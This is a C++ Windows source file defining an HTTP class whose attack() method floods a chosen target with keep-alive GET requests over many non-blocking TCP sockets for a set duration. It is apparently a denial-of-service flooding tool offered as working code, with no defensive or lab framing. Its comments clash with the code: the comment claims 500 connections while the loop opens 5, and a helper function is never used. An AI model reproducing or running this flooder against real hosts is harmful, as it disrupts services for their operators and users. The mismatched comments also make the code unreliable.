#include "HTTP.h"
#include <iostream>
#include <chrono>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <random>
#include <windows.h>
#include <vector>
#include <thread>
#include <mutex>

#pragma comment(lib, "ws2_32.lib")


HTTP::HTTP(const std::string& target, int port, int duration) : target(target), port(port), duration(duration) {
}

std::string randomBitShift(const std::string& input) {
    std::random_device rd;
    std::mt19937 gen(rd());
    std::uniform_int_distribution<> dis(1, input.size() - 1);
    int shift = dis(gen);
    std::string shifted = input;
    std::rotate(shifted.begin(), shifted.begin() + shift, shifted.end());
    return shifted;
}

void HTTP::attack() {
    struct addrinfo hints {}, * result;
    memset(&hints, 0, sizeof(hints));
    hints.ai_family = AF_INET;       // IPv4
    hints.ai_socktype = SOCK_STREAM; // TCP
    hints.ai_protocol = IPPROTO_TCP; // TCP protocol

    // Resolve the domain name into an IP address
    int addrResult = getaddrinfo(target.c_str(), nullptr, &hints, &result);
    if (addrResult != 0) {
        std::cerr << "getaddrinfo failed: " << WSAGetLastError() << std::endl;
        return;
    }

    sockaddr_in server_addr{};
    server_addr.sin_family = AF_INET;
    server_addr.sin_port = htons(port);
    server_addr.sin_addr = ((struct sockaddr_in*)result->ai_addr)->sin_addr;

    freeaddrinfo(result);  // Free the address info structure

    auto start_time = std::chrono::steady_clock::now();

    std::vector<SOCKET> sockets;

    // Open exactly 500 connections
    for (int i = 0; i < 5; ++i) {
        SOCKET sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
        if (sock == INVALID_SOCKET) 
            continue;

        u_long mode = 1; // Non-blocking mode
        ioctlsocket(sock, FIONBIO, &mode);

        int connect_result = connect(sock, (struct sockaddr*)&server_addr, sizeof(server_addr));
        if (connect_result == SOCKET_ERROR) {
            int error = WSAGetLastError();
            if (error != WSAEWOULDBLOCK && error != WSAEINPROGRESS) {
                closesocket(sock);
                continue;
            }
        }
        sockets.push_back(sock);
    }

    fd_set writeSet;
    timeval timeout;
    timeout.tv_sec = 0;
    timeout.tv_usec = 10000; // 10ms

    // Send requests on all open connections until the duration expires
    while (std::chrono::duration_cast<std::chrono::seconds>(std::chrono::steady_clock::now() - start_time).count() < duration) {
        FD_ZERO(&writeSet);

        // Protect access to sockets while iterating
        {
            for (auto sock : sockets) {
                if (sock != INVALID_SOCKET) {
                    FD_SET(sock, &writeSet);
                }
            }
        }

        select(0, nullptr, &writeSet, nullptr, &timeout);

        {
            for (auto& sock : sockets) {
                if (FD_ISSET(sock, &writeSet)) {
                    std::string http_request = "GET / HTTP/1.1\r\n"
                        "Host: " + target + "\r\n"
                        "Connection: keep-alive\r\n\r\n";

                    int send_result = send(sock, http_request.c_str(), http_request.size(), 0);
                    if (send_result == SOCKET_ERROR) {
                        shutdown(sock, SD_BOTH); // Gracefully shutdown the socket before closing
                        closesocket(sock);
                        sock = INVALID_SOCKET; // Mark as invalid to prevent further use
                    }
                }
            }

            // Clean up invalid sockets (periodically)
            sockets.erase(
                std::remove_if(sockets.begin(), sockets.end(), [](SOCKET sock) { return sock == INVALID_SOCKET; }),
                sockets.end()
            );
        }
    }
    {

        for (auto sock : sockets) {
            if (sock != INVALID_SOCKET) {
                shutdown(sock, SD_BOTH); // Gracefully shutdown the socket
                closesocket(sock);
            }
        }
    }
}
